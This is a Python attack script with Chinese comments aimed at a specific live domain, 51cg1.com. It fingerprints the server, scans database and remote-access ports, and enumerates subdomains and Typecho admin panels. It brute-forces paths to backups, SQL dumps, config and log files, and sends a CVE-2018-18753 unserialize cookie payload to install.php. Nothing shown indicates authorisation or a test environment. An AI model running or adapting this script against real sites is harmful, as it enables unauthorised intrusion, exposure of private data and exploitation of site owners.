# -*- coding: utf-8 -*-
"""
深度侦察 - 51cg1.com
1. 识别技术栈（PHP/Java）
2. 端口扫描
3. 旁站攻击
4. CMS后台地址
"""

import requests
import urllib3
import re
import socket
urllib3.disable_warnings()

target = "51cg1.com"
target_url = f"http://{target}"
s = requests.Session()
s.verify = False

print("="*80)
print("DEEP RECONNAISSANCE - 51cg1.com")
print("="*80)

# 1. 识别技术栈
print("\n[1] Technology Stack Detection")
print("-"*80)

try:
    r = s.get(target_url, timeout=10)
    headers = r.headers
    
    # 检查响应头
    print(f"Server: {headers.get('Server', 'Unknown')}")
    print(f"X-Powered-By: {headers.get('X-Powered-By', 'Not found')}")
    
    # 检查Cookie
    cookies = headers.get('Set-Cookie', '')
    print(f"Cookies: {cookies[:100] if cookies else 'None'}")
    
    # 判断是PHP还是Java
    is_php = False
    is_java = False
    
    # PHP特征
    if 'PHP' in headers.get('X-Powered-By', ''):
        is_php = True
        print("[+] PHP detected in X-Powered-By header")
    
    if 'PHPSESSID' in cookies:
        is_php = True
        print("[+] PHP detected (PHPSESSID cookie)")
    
    if '.php' in r.text or '<?php' in r.text:
        is_php = True
        print("[+] PHP detected in HTML")
    
    # Java特征
    if 'JSESSIONID' in cookies:
        is_java = True
        print("[+] Java detected (JSESSIONID cookie)")
    
    if 'Servlet' in headers.get('X-Powered-By', ''):
        is_java = True
        print("[+] Java detected (Servlet)")
    
    if '.jsp' in r.text or '.do' in r.text:
        is_java = True
        print("[+] Java detected in HTML")
    
    # 结论
    if is_php:
        print("\n[!] TECHNOLOGY: PHP")
        tech = "PHP"
    elif is_java:
        print("\n[!] TECHNOLOGY: Java")
        tech = "Java"
    else:
        print("\n[?] TECHNOLOGY: Unknown (likely static or other)")
        tech = "Unknown"
    
except Exception as e:
    print(f"[-] Error: {e}")
    tech = "Unknown"

# 2. 端口扫描
print("\n[2] Port Scanning")
print("-"*80)

# 获取IP地址
try:
    ip = socket.gethostbyname(target)
    print(f"[+] IP Address: {ip}")
except:
    print("[-] Cannot resolve IP")
    ip = None

if ip:
    # 扫描常见端口
    common_ports = [
        (21, "FTP"),
        (22, "SSH"),
        (23, "Telnet"),
        (25, "SMTP"),
        (80, "HTTP"),
        (443, "HTTPS"),
        (3306, "MySQL"),
        (3389, "RDP"),
        (5432, "PostgreSQL"),
        (6379, "Redis"),
        (8080, "HTTP-Alt"),
        (8443, "HTTPS-Alt"),
        (27017, "MongoDB"),
    ]
    
    open_ports = []
    for port, service in common_ports:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(1)
        result = sock.connect_ex((ip, port))
        if result == 0:
            print(f"[+] Port {port} ({service}) is OPEN")
            open_ports.append((port, service))
        sock.close()
    
    if not open_ports:
        print("[-] No common ports open (or filtered)")

# 3. 旁站攻击（同IP其他网站）
print("\n[3] C-Class Network Scan (Same IP Sites)")
print("-"*80)

if ip:
    # 尝试反查同IP的其他域名
    print(f"[*] Checking other sites on {ip}...")
    
    # 方法1: 尝试直接访问IP
    try:
        r = s.get(f"http://{ip}", timeout=5)
        if r.status_code == 200:
            print(f"[+] Direct IP access works: http://{ip}")
            print(f"    Title: {re.search(r'<title>(.*?)</title>', r.text, re.I).group(1) if re.search(r'<title>(.*?)</title>', r.text, re.I) else 'No title'}")
    except:
        print(f"[-] Cannot access IP directly")
    
    # 方法2: 尝试常见的子域名
    subdomains = ['www', 'blog', 'admin', 'test', 'dev', 'api', 'mail', 'ftp']
    print(f"\n[*] Testing subdomains...")
    for sub in subdomains:
        test_domain = f"{sub}.{target}"
        try:
            test_ip = socket.gethostbyname(test_domain)
            if test_ip == ip:
                print(f"[+] Found subdomain on same IP: {test_domain}")
                try:
                    r = s.get(f"http://{test_domain}", timeout=3)
                    if r.status_code == 200:
                        print(f"    Accessible: Yes")
                except:
                    print(f"    Accessible: No")
        except:
            pass

# 4. CMS后台地址深度探测
print("\n[4] CMS Admin Panel Deep Search")
print("-"*80)

# Typecho特定路径
typecho_paths = [
    '/admin',
    '/admin/',
    '/admin/index.php',
    '/admin/login.php',
    '/admin.php',
    '/usr/admin',
    '/usr/admin/',
    '/install.php',
    '/install/',
]

print("[*] Testing Typecho admin paths...")
for path in typecho_paths:
    url = target_url + path
    try:
        r = s.get(url, timeout=5, allow_redirects=False)
        
        # 检查是否是真实的后台
        if r.status_code == 200:
            # 检查内容
            if 'login' in r.text.lower() or 'admin' in r.text.lower():
                print(f"[!] FOUND: {url}")
                print(f"    Status: {r.status_code}")
                print(f"    Size: {len(r.text)} bytes")
                
                # 检查是否有登录表单
                if '<form' in r.text and ('password' in r.text.lower() or 'passwd' in r.text.lower()):
                    print(f"    Has login form: YES")
                    print(f"    [!!!] THIS IS THE REAL ADMIN PANEL!")
        
        elif r.status_code == 301 or r.status_code == 302:
            location = r.headers.get('Location', '')
            print(f"[*] {url} -> Redirect to {location}")
    
    except Exception as e:
        pass

# 5. 根据技术栈测试CVE
print("\n[5] CVE Testing Based on Technology")
print("-"*80)

if tech == "PHP":
    print("[*] Testing PHP-specific vulnerabilities...")
    
    # Typecho已知漏洞
    print("\n[*] Typecho CVE Testing:")
    
    # CVE-2018-18753: Typecho反序列化RCE
    print("    [*] CVE-2018-18753: Typecho Unserialize RCE")
    try:
        payload = '__typecho_config=YToyOntzOjc6ImFkYXB0ZXIiO3M6NToibXlzcWwiO3M6NjoicHJlZml4IjtzOjEzOiJ0eXBlY2hvX2FkbWluIjt9'
        r = s.get(f"{target_url}/install.php?finish", 
                 cookies={'__typecho_config': payload}, 
                 timeout=5)
        if 'error' not in r.text.lower():
            print("        [?] Possible vulnerability")
    except:
        pass
    
    # 测试文件上传
    print("\n    [*] Testing file upload...")
    upload_paths = [
        '/admin/write-post.php',
        '/admin/manage-medias.php',
        '/action/upload',
    ]
    for path in upload_paths:
        try:
            r = s.get(target_url + path, timeout=3)
            if r.status_code == 200:
                print(f"        [+] Found upload endpoint: {path}")
        except:
            pass

elif tech == "Java":
    print("[*] Testing Java-specific vulnerabilities...")
    print("    [*] Struts2 vulnerabilities")
    print("    [*] Spring Boot actuator")
    print("    [*] Shiro deserialization")

# 6. 目录爆破（更深入）
print("\n[6] Deep Directory Bruteforce")
print("-"*80)

deep_paths = [
    # 备份文件
    '/backup',
    '/backup.zip',
    '/backup.tar.gz',
    '/www.zip',
    '/web.zip',
    '/site.zip',
    '/backup.sql',
    '/dump.sql',
    '/database.sql',
    
    # 配置文件
    '/config',
    '/config.php',
    '/configuration.php',
    '/settings.php',
    
    # 上传目录
    '/upload',
    '/uploads',
    '/files',
    '/attachments',
    
    # 日志文件
    '/logs',
    '/log',
    '/error.log',
    '/access.log',
    
    # 测试文件
    '/test',
    '/test.php',
    '/phpinfo.php',
    '/info.php',
]

print("[*] Testing deep paths...")
found_paths = []
for path in deep_paths:
    url = target_url + path
    try:
        r = s.get(url, timeout=3, allow_redirects=False)
        if r.status_code == 200 and len(r.text) > 200:
            print(f"[!] FOUND: {url}")
            print(f"    Size: {len(r.text)} bytes")
            found_paths.append(url)
    except:
        pass

# 总结
print("\n" + "="*80)
print("SUMMARY")
print("="*80)

print(f"\nTarget: {target}")
print(f"IP: {ip if ip else 'Unknown'}")
print(f"Technology: {tech}")

if open_ports:
    print(f"\nOpen Ports: {len(open_ports)}")
    for port, service in open_ports:
        print(f"  - {port} ({service})")

if found_paths:
    print(f"\nAccessible Paths: {len(found_paths)}")
    for path in found_paths:
        print(f"  - {path}")

print("\n" + "="*80)
